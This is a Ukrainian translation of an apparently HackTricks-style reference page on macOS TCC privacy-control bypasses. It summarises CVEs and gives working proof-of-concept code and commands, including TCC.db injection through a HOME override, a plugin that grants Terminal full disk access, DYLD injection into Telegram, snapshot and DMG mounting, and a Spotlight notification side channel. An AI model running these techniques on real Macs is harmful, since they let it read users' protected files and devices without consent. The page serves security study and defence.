# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Обхід TCC у macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Докладніше про сховище дозволів TCC і визначення відправника та цілі в Automation див. в [огляді TCC у macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>За функціональністю

### <span class="translation-source-anchor" id="write-bypass"></span>Обхід захисту від запису

Це не обхід захисту, а просто принцип роботи TCC: **він не захищає від запису**. Якщо Terminal **не має доступу до читання вмісту теки «Робочий стіл» користувача, він усе одно може записувати до неї**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

До нового **файлу** додається **розширений атрибут `com.apple.macl`** , щоб надати **програмі, яка його створила** , доступ до читання.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Клікджекінг у TCC

Можна **розмістити вікно поверх запиту TCC** , щоб змусити користувача **прийняти** його, не помітивши цього. PoC можна знайти в [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Запит TCC від довільної програми

Зловмисник може **створити програми з будь-якою назвою** (наприклад, Finder, Google Chrome тощо) у файлі **`Info.plist`** і змусити їх запитувати доступ до певного місця, захищеного TCC. Користувач думатиме, що доступ запитує справжня програма.\
Крім того, можна **видалити справжню програму з Dock і розмістити там фальшиву**, тож, коли користувач натисне на фальшиву (яка може використовувати ту саму іконку), вона зможе викликати справжню програму, запитати дозволи TCC і запустити шкідливе ПЗ, змусивши користувача повірити, що доступ запросила справжня програма.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Додаткову інформацію та приклад коду див. тут:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Обхід захисту через SSH

За замовчуванням доступ через **SSH мав «Повний доступ до диска»**. Щоб вимкнути його, потрібно залишити SSH у списку, але вимкнути (видалення зі списку не скасує ці привілеї):<sup>[[2]](#references)</sup>

![Запит TCC від довільної програми — обхід захисту через SSH: за замовчуванням доступ через SSH мав «Повний доступ до диска». Щоб вимкнути його, потрібно залишити SSH у списку, але вимкнути (видалення зі списку...](<../../../../../images/image (1077).png>)

Тут наведено приклади того, як деяким **шкідливим програмам вдалося обійти цей захист**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Зверніть увагу: тепер, щоб увімкнути SSH, потрібен **повний доступ до диска**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Обробка розширень — CVE-2022-26767

Атрибут **`com.apple.macl`** додається до файлів, щоб надати **певній програмі дозвіл на їх читання.** Цей атрибут встановлюється, коли файл **перетягують\&на** програму, або коли користувач **двічі клацає** файл, щоб відкрити його в **програмі за замовчуванням**.

Отже, користувач може **зареєструвати шкідливу програму** для обробки всіх розширень і викликати Launch Services, щоб **відкрити** будь-який файл (у результаті шкідлива програма отримає доступ до його читання).<sup>[[23]](#references)</sup>

### iCloud

З правом **`com.apple.private.icloud-account-access`** можна зв’язатися зі службою XPC **`com.apple.iCloudHelper`** , яка **надасть токени iCloud**.

**iMovie** і **Garageband** мали це та інші права, які це дозволяли.

Щоб дізнатися більше про **інформацію** щодо експлойту для **отримання токенів iCloud** із цього дозволу, перегляньте доповідь: [**#OBTS v5.0: «Що відбувається на вашому Mac, залишається в iCloud від Apple?!» — Войцех Регула**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Витік даних через назви сповіщень Darwin в імпортерах Spotlight

Імпортер Spotlight може прочитати файл, який Spotlight передає в його зворотний виклик `GetMetadataForFile`, навіть якщо звичайний процес без повного доступу до диска не може його прочитати. На відміну від [впровадження коду в процес, авторизований TCC](../macos-tcc-credential-and-data-theft.md), для цього потрібен локальний доступ, що дає змогу встановити імпортер, а також відповідна подія індексування Spotlight. Імпортер працює в ізольованому середовищі, але сповіщення Darwin, що містять лише назву, можуть передавати байти слухачеві за межами цього середовища. Це канал витоку даних, а не спосіб отримати root-доступ чи довільний доступ до файлів з імпортера.<sup>[[24]](#references)</sup>

Укажіть тип цільового файлу в `CFBundleDocumentTypes` → `LSItemContentTypes` у файлі `Info.plist` імпортера, а потім установіть пакет у `~/Library/Spotlight/` або `Contents/Library/Spotlight/` програми. Перевірте реєстрацію командою `mdimport -L`. У розділі [«Імпортери Spotlight»](../../../../macos-auto-start-locations.md#spotlight-plugins) описано розміщення пакетів і зіставлення типів файлів. Імпортер отримує лише файли, для яких його вибирає Spotlight; зазвичай перевагу має вже наявний імпортер. У macOS 26 Tahoe команда `mdimport -i` у згаданих тестах не завжди надійно запускала негайне рекурсивне індексування, тоді як `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` запитувала повторний імпорт UTI, які цей імпортер заявляв.<sup>[[24]](#references)</sup>

Для перевірки каналу запустіть слухач поза ізольованим середовищем командою `notifyutil -w TEST_TEST_TEST`, а потім надішліть сповіщення за допомогою `CFNotificationCenterGetDarwinNotifyCenter()` з об’єктом `NULL` і параметром `userInfo`. На відміну від розподіленого сповіщення з даними `userInfo`, сповіщення Darwin містить лише свою назву. Для двійкових даних зареєструйте зовнішній слухач для десяткових назв від `0` до `255` за допомогою `notify_register_dispatch`; зіставте реєстрацію кожного зворотного виклику з відповідним значенням байта. Усередині `GetMetadataForFile` прочитайте лише наданий Spotlight шлях `pathToFile` і надішліть кожен байт як десяткову назву сповіщення:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Слухач відновлює послідовність байтів, а не читає сам файл, захищений TCC. Опублікований PoC відновив перші 64 байти `knowledgeC.db` з термінала без повного доступу до диска, коли SIP був увімкнений у macOS 26. Це канал із низькою пропускною здатністю, непридатний для надійного масового копіювання: Spotlight може не індексувати цільовий файл або не переіндексувати його, а паралельні екземпляри імпортера можуть перемішувати потоки сповіщень. Інші механізми обходу меж ізольованого середовища див. у матеріалі [«Налагодження та обхід пісочниці macOS»](../../macos-sandbox/macos-sandbox-debug-and-bypass/).<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Автоматизація

Програма з дозволом **`kTCCServiceAppleEvents`** зможе **керувати іншими програмами**. Це означає, що вона зможе **зловживати дозволами, наданими іншим програмам**.<sup>[[2]](#references)</sup>

Докладніше про AppleScript див.:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Наприклад, якщо програма має **дозвіл на автоматизацію для `iTerm`**, як-от у цьому прикладі, де **`Terminal`** має доступ до iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Доступ до iTerm

Terminal, який не має FDA, може викликати iTerm, що має його, і використовувати його для виконання дій:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Доступ до Finder

Або якщо програма має доступ до Finder, вона може виконати такий скрипт:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Поведінка програм

### <span class="translation-source-anchor" id="cve-20209934---tcc"></span>CVE-2020–9934 — TCC <a href="#c19b" id="c19b"></a>

Користувацький **демон tccd** використовував змінну середовища **`HOME`** **env** , щоб отримати доступ до бази даних TCC користувача за адресою: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Згідно з [цим дописом на Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) і оскільки демон TCC запускається через `launchd` у домені поточного користувача, можна **контролювати всі змінні середовища** , що передаються йому.<sup>[[19]](#references)</sup>\
Отже, **зловмисник міг задати змінну середовища `$HOME`** у **`launchctl`** , щоб вказати на **контрольований** **каталог**, **перезапустити** демон **TCC** , а потім **безпосередньо змінити базу даних TCC** , щоб надати собі **усі доступні дозволи TCC** , не запитуючи дозволу в кінцевого користувача.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 — Notes

Notes мала доступ до захищених TCC розташувань, але нова нотатка **зберігалася в незахищеному розташуванні**. Тому зловмисник міг попросити Notes скопіювати захищений файл у нотатку, а потім отримати доступ до скопійованих даних у незахищеному розташуванні:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 — Translocation

Бінарний файл `/usr/libexec/lsd` із бібліотекою `libsecurity_translocate` мав дозвіл `com.apple.private.nullfs_allow`, який дозволяв створити монтування **nullfs** , а також дозвіл `com.apple.private.tcc.allow` із **`kTCCServiceSystemPolicyAllFiles`** для доступу до всіх файлів.

Можна було додати атрибут карантину до «Library», викликати службу XPC **`com.apple.security.translocation`** , після чого вона зіставляла Library з **`$TMPDIR/AppTranslocation/d/d/Library`** , де можна було **отримати доступ** до всіх документів у Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 — перегони символьних посилань у FileProvider

Програми, що передають файлові операції **привілейованому допоміжному процесу** (у цьому випадку **`fileproviderd`** / `Files.app`), копіюють або переміщують елементи **від імені користувача**, тож копіювання виконується з привілеями допоміжного процесу, а не того, хто його викликав.

Jamf Threat Labs показала, що перевірку символьного посилання перед операцією можна обійти за допомогою **атаки на перегони**: замість створення символьного посилання на **останньому** компоненті шляху (який перевіряється), зловмисник підмінює **проміжний** каталог у шляху **після того, як копіювання вже почалося**. Потім привілейований допоміжний процес переходить за контрольованим зловмисником посиланням і читає або записує дані в захищених TCC розташуваннях **без жодного запиту дозволу**.<sup>[[5]](#references)</sup>

Каталоги, шлях до яких **не** захищено випадковим UUID (наприклад, `~/Library/Mobile Documents/com~apple~CloudDocs`), є найпростішими цілями, оскільки зловмисник може передбачити повний шлях для атаки на перегони.

> [!TIP]
> Ось типовий шаблон, на який варто звертати увагу: **будь-який привілейований процес, який розв’язує шлях більше одного разу** (перевірка з подальшим використанням або `rename()`/`copyfile()`, які окремо розв’язують шлях до джерела й призначення), можна атакувати, підмінивши каталог посеред шляху. Лише `O_NOFOLLOW_ANY`, `openat()` для вже відкритого дескриптора каталогу або `realpath()` із повторною перевіркою справді усувають цю вразливість.

Докладніше — у [**матеріалі Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` можна зібрати з `SQLITE_ENABLE_SQLLOG`, що додає механізм журналювання, керований змінними середовища ([вихідний файл `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – для **кожної відкритої бази даних** у `path` записується **копія файла бази даних** і журнал SQL-виразів (каталог має вже існувати).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – створювати **нову копію щоразу** , коли базу даних відкривають або приєднують, замість повторного використання наявної.
- **`SQLITE_SQLLOG_CONDITIONAL`** – записувати з’єднання в журнал, лише якщо поруч з основною базою даних є файл `<database>-sqllog`.

Якщо вдасться впровадити цю змінну в процес, який має **FDA** і відкриває бази даних SQLite, він без проблем **скопіює ці захищені бази даних** до каталогу, який ви контролюєте. Оскільки ім’я файла призначення формується з даних, контрольованих зловмисником, **символічне посилання, розміщене за шляхом призначення** , перетворює той самий примітив на **довільний запис у файл** із привілеями цільового процесу.

### **SQLITE_AUTO_TRACE**

Якщо встановити змінну середовища **`SQLITE_AUTO_TRACE`** , бібліотека **`libsqlite3.dylib`** почне **записувати в журнал** усі SQL-запити. Цю бібліотеку використовували багато програм, тож можна було записувати в журнал усі їхні запити SQLite.<sup>[[22]](#references)</sup>

Кілька програм Apple використовували цю бібліотеку для доступу до інформації, захищеної TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Пошук запису у файли, керованого змінними середовища

Два попередні приклади ілюструють ту саму загальну техніку, тож варто пошукати й інші: **фреймворки, завантажені в програми з привілеями TCC, часто мають змінні середовища для налагодження та журналювання, через які процес створює файл за шляхом, контрольованим викликачем**.

Алгоритм пошуку:

1. Виберіть ціль із FDA або іншим цінним дозволом TCC (`Music`, `TV`, `Terminal`, агенти MDM...) і перелічіть пов’язані з нею фреймворки (`otool -L`, `vmmap`).
2. Знайдіть у цих фреймворках рядки `getenv`: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Задайте змінні-кандидати за допомогою `launchctl setenv NAME /path/you/control`, запустіть програму й відстежте її дії у файловій системі за допомогою `fs_usage -w -f filesys <pid>` або `sudo fs_usage | grep <path>`.
4. Якщо процес **створює файл або змінює його назву** у вашому каталозі, у вас є примітив запису: спрямуйте шлях призначення на символічне посилання (або організуйте гонку з проміжним каталогом, як у наведеному вище CVE-2024-44131), щоб перенаправити запис до `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Є два обмеження. По-перше, **змінні `DYLD_*` ігноруються для бінарних файлів із посиленим режимом виконання** , якщо програма не містить посвідчення [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) («логічне значення, яке вказує, чи можуть на програму впливати змінні середовища динамічного компонувальника, які можна використовувати для впровадження коду в процес програми») — див. також [Нотаризація: посилений режим виконання](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). По-друге, Apple вилучає окремі змінні налагодження фреймворків після повідомлень про них, тож змінна, яка працювала в одній версії macOS, часто зникає в наступній. Якщо після встановлення змінної програма мовчки відмовляється запускатися, вважайте, що цю змінну вже відфільтровано.<sup>[[7]](#references)[[8]](#references)</sup>

Див. [Перехоплення macOS Dyld і DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md), щоб дізнатися про аналогічний прийом зі змінними компонувальника.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Віддалений робочий стіл Apple

Маючи права root, ви могли б увімкнути цю службу, і **агент ARD матиме повний доступ до диска** . Тоді користувач може зловживати цим, змусивши його скопіювати нову **базу даних користувача TCC**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>За **NFSHomeDirectory**

TCC використовує базу даних у теці HOME користувача для керування доступом до ресурсів, специфічних для цього користувача, за шляхом **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Отже, якщо користувачеві вдасться перезапустити TCC зі змінною середовища $HOME, що вказує на **іншу теку**, він зможе створити нову базу даних TCC за шляхом **/Library/Application Support/com.apple.TCC/TCC.db** і змусити TCC надати будь-якому застосунку будь-який дозвіл TCC.

> [!TIP]
> Зауважте, що Apple використовує налаштування, збережене в профілі користувача в атрибуті **`NFSHomeDirectory`** , як **значення `$HOME`**, тож якщо ви скомпрометуєте застосунок, який має дозвіл змінювати це значення (**`kTCCServiceSystemPolicySysAdminFiles`**), ви можете **використати** цей варіант для обходу TCC.

### <span class="translation-source-anchor" id="cve-20209934---tcc-1"></span>[CVE-2020–9934 — TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 — Утиліта каталогів](#cve-2020-27937-directory-utility-1)

### <span class="translation-source-anchor" id="cve-2021-30970---powerdir"></span>CVE-2021-30970 — Powerdir

У **першому POC** використовуються [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) та [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) для зміни теки **HOME** користувача.

1. Отримайте blob _csreq_ цільового застосунку.
2. Створіть підроблений файл _TCC.db_ із потрібним доступом і blob _csreq_ .
3. Експортуйте запис користувача в Directory Services за допомогою [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Змініть запис у Directory Services, щоб змінити домашню теку користувача.
5. Імпортуйте змінений запис Directory Services за допомогою [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Зупиніть _tccd_ користувача та перезавантажте процес.

У другому POC використовувався **`/usr/libexec/configd`** , що мав дозвіл `com.apple.private.tcc.allow` зі значенням `kTCCServiceSystemPolicySysAdminFiles`.\
Можна було запустити **`configd`** з параметром **`-t`** , що дозволяло зловмиснику вказати **власний пакет для завантаження**. Отже, експлойт **замінює** спосіб зміни домашньої теки користувача за допомогою **`dsexport`** і **`dsimport`** на ін’єкцію коду в **`configd`**.

Щоб дізнатися більше, перегляньте [**оригінальний звіт**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Через ін’єкцію в процес

Існують різні методи ін’єкції коду в процес і використання його привілеїв TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Крім того, найпоширеніший спосіб ін’єкції в процес для обходу TCC — через **плагіни (завантаження бібліотеки)**.\
Плагіни — це додатковий код, зазвичай у формі бібліотек або файлів plist, який **завантажує основна програма** та виконує в її контексті. Отже, якщо основна програма мала доступ до файлів, захищених TCC (через надані дозволи або ентайтлменти), **власний код також матиме його**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 — Directory Utility

Програма `/System/Library/CoreServices/Applications/Directory Utility.app` мала ентайтлмент **`kTCCServiceSystemPolicySysAdminFiles`**, завантажувала плагіни з розширенням **`.daplug`** і **не використовувала захищене середовище виконання** .

Щоб використати цю вразливість, **`NFSHomeDirectory`** **змінюють** (зловживаючи попереднім ентайтлментом), щоб **отримати контроль над базою даних TCC користувача** й обійти TCC.

Щоб дізнатися більше, перегляньте [**оригінальний звіт**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2020-29621---coreaudiod"></span>CVE-2020-29621 — Coreaudiod

Бінарний файл **`/usr/sbin/coreaudiod`** мав ентайтлменти `com.apple.security.cs.disable-library-validation` і `com.apple.private.tcc.manager`. Перший **дозволяв ін’єкцію коду** , а другий надавав доступ до **керування TCC**.

Цей бінарний файл дозволяв завантажувати **сторонні плагіни** з теки `/Library/Audio/Plug-Ins/HAL`. Отже, за допомогою цього PoC можна було **завантажити плагін і зловживати дозволами TCC** :<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Щоб дізнатися більше, перегляньте [**оригінальний звіт**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Плагіни рівня абстракції пристроїв (DAL)

Системні програми, що відкривають відеопотік камери через Core Media I/O (програми з **`kTCCServiceCamera`**), завантажують **у свій процес ці плагіни** , розташовані в `/Library/CoreMediaIO/Plug-Ins/DAL` (на них не поширюється обмеження SIP).

Достатньо зберегти там бібліотеку зі звичайним **конструктором** , щоб **ін’єктувати код**.

Це стосувалося кількох програм Apple.

### Firefox

Програма Firefox мала ентайтлменти `com.apple.security.cs.disable-library-validation` і `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Щоб дізнатися, як легко використати цю вразливість, [**перегляньте оригінальний звіт**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Бінарний файл `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` мав ентайтлменти **`com.apple.private.tcc.allow`** і **`com.apple.security.get-task-allow`**, які дозволяли ін’єктувати код у процес і використовувати привілеї TCC.

### <span class="translation-source-anchor" id="cve-2023-26818---telegram"></span>CVE-2023-26818 — Telegram

Telegram мала ентайтлменти **`com.apple.security.cs.allow-dyld-environment-variables`** і **`com.apple.security.cs.disable-library-validation`**, тож їх можна було використати для **отримання доступу до дозволів** , наприклад, для запису відео камерою. Ви можете [**знайти корисне навантаження в описі**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Зверніть увагу: щоб завантажити бібліотеку за допомогою змінної середовища, було створено **власний plist-файл** для впровадження цієї бібліотеки, а для її запуску використано **`launchctl`** :<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Через виклик open

Викликати **`open`** можна навіть у пісочниці

### <span class="translation-source-anchor" id="terminal-scripts"></span>Сценарії Terminal

Досить часто Terminal надають **повний доступ до диска (FDA)**, принаймні на комп’ютерах, якими користуються технічні фахівці. Також можна запускати за його допомогою сценарії **`.terminal`** .

Сценарії **`.terminal`** — це plist-файли, як-от цей, із командою для виконання у ключі **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Програма може записати сценарій Terminal у розташування на кшталт /tmp і запустити його командою на зразок:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Монтуванням

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — обхід TCC і підвищення привілеїв через mount_apfs

**Будь-який користувач** (навіть без привілеїв) може створити й змонтувати знімок Time Machine та **отримати доступ ДО ВСІХ файлів** у цьому знімку.\
**Єдиний необхідний привілей** — це надання програмі (наприклад, `Terminal`) **повного доступу до диска** (FDA, `kTCCServiceSystemPolicyAllfiles`), який має надати адміністратор.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Докладніше пояснення [**наведено в оригінальному звіті**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 і CVE-2021-30808 — монтування поверх файлу TCC

Хоча файл бази даних TCC захищений, можна було **змонтувати каталог поверх нього** , підмінивши його новим файлом TCC.db:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Перегляньте **повний експлойт** в [**оригінальному описі**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Як пояснено в [оригінальному описі](https://www.kandji.io/blog/macos-audit-story-part2), у цій уразливості використовувався `diskarbitrationd`.<sup>[[16]](#references)</sup>

